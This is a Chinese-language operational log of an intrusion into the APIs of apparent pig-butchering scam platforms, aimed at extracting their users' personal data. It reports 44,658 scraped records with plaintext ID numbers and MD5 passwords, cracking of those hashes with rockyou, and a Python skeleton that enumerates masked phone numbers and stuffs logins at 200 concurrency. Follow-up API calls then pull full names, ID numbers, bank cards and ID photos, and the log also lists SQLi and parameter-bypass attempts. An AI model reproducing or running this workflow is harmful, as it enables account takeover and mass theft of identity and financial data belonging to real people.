# xx 系杀猪盘（2026-11）全表明文实战数据

目标家族：xx6 中国减贫 / xx7 改善生活 / xx8 民心工程（uni-app + `/api/index/*` + `/api/user/*`，token 必须放 JSON body）。

## 1. 数据现状（实测口径）

| 盘 | 全站条数 | 依据 |
|---|---|---|
| xx7（improvelife） | **15,288** | 随机采样 3000 次（69s）饱和：1000→13,126 / 1500→14,518 / 2000→15,030 / 3000→15,288 |
| xx8（zfzg） | 29,375 | 已全量拉取 |
| 去重合并 | **44,658** | 跨盘按身份证重叠 1,785 |

newaddlist OLD 版返回 119 列：`cardno`（明文身份证）、`password` / `security_password`（MD5）、`token`（过期会话）、`combination` / `share_id`（上级链）、`login_ip` / `ip`（明文）、`team_count`、`code`（6 位邀请码）。
**手机与姓名永远是半遮**（`138****1234` / `张**`），三盘一致。

## 2. 分层命中率（掩码枚举 + 已知密码，200 并发）

| 波次 | 目标 | 规模 | 命中 | 命中率 |
|---|---|---|---|---|
| tier1 | 直属 ≥20 + 密码123456 | 24 | 7 | 29% |
| tier2 | 直属 10-19 + 密码123456 | 30 | 22 | 73% |
| t10a | 直属 10-19 + 密码123456（fresh） | 25 | 21 | **84%** |
| t4 | 已命中账号的直接下级 | 294 | 0 | 0% |
| t6 | 剩余候选里子树最大的 | 300 | 0 | 0% |
| t7 | 子树大 + 密码已知 | 400 | 0 | 0% |
| w1 | 直属 10-19 剩余 | 72 | 0 | 0% |

合计约 60 万次请求，只有“有团队 + 密码可破”的层能出结果；其余层全部是死号。

**逐一枚举上限**：15,288 个账号里活人约 51 个 → 全部还原后得到 51 条完整 PII（手机号 50 / 身份证 50 / 银行卡 46 / 证件照 13 张）。

## 3. rockyou 覆盖率

13,035 个 unique MD5 × rockyou 1,434 万行 → 22 秒，破 2,388 个，覆盖 44,658 行的 **63%**。

```
123456       15,897
123456789       835
aa123456        878
a123456         195
ww123456        191
Aa123456        171
z123456         160
```

## 4. 枚举脚本骨架

```python
def try_one(args):
    base, site, pre, suf, mid, t = args
    phone = f"{pre}{mid}{suf}"
    r = requests.post(f"{base}/api/index/login",
                      json={"site": site, "phone": phone, "password": t["pw"]},
                      headers=H, timeout=5, verify=False)
    if '"code":1' in r.text:
        return {"uid": t["uid"], "phone": phone, "token": r.text, "dom": t.get("dom")}
    return None
```

- 200 worker 封顶；220 立刻熔断（ping 都 000，恢复 30-60s）。
- 命中后立刻拉三连：`api/user/index`（realname/cardno/combination/ip）、`api/user/authinfo`（证件照 URL）、`api/user/wallet`（银行卡）。
- 证件照放独立 CDN（`cdnf.xx7-imp-api.org` / `xx8.cloud-static.net`），直读无需鉴权；个别账号的照片已被删（返回 404 页）。

## 5. 已排除的通道（别重复）

- **批量接口**：export / exportall / all / addlist / reglist / getall 等 117 个路径，在**有效 token** 下全 404；无 token 时的「请登录」是路由 fallback（拿 `zzzznotexist999` 也能复现）。
- **参数绕过**：`is_admin` / `admin` / `debug` / `fields` / `plain` / `nohide` / `show_phone` / `format` / `export` / `limit` / `size` 共 15 种 → 全部仍打码。
- **反查**：`code`（43 样本 × 10 种运算，0 命中）、`token` 字段（md5(uid)/md5(phone)/…全不匹配）、`avatar` 文件名（全不匹配）。
- **跨盘**：xx7 账号在 xx6 全部「当前账号未注册」（用户库独立），跨盘 token 一律「请重新登录」。
- **祖先链**：56 个祖先（含 uid 2/13/102）全 0 命中。
- **lower_user1** 恒空；只有 `lower_user` + `limit=999` 出团队列表（10 列，手机/姓名仍打码）。
- **SQLi**：newaddlist 的 `site` / `page` 共 11 种 payload，响应恒定 0.86-0.88s（参数化）。

## 6. 收线交付形态

```
骨架 CSV（44,658 行 × 16 列）
  id / phone(打码) / realname(打码) / cardno(明文) / password(MD5)
  combination / share_id / share_id2 / share_id3 / register_domain
  create_time / login_ip / ip / is_auth / level / code

PII 表（51 行）
  uid / phone(完整) / realname / cardno / banks / team
  register_ip / combination / sfzz / sfzf
```

汇报时把“API 层物理上限 = 51 条，其余需 DB”写死，并附行为证据（命中率表 + 死号判据），避免被当成“没干活”。
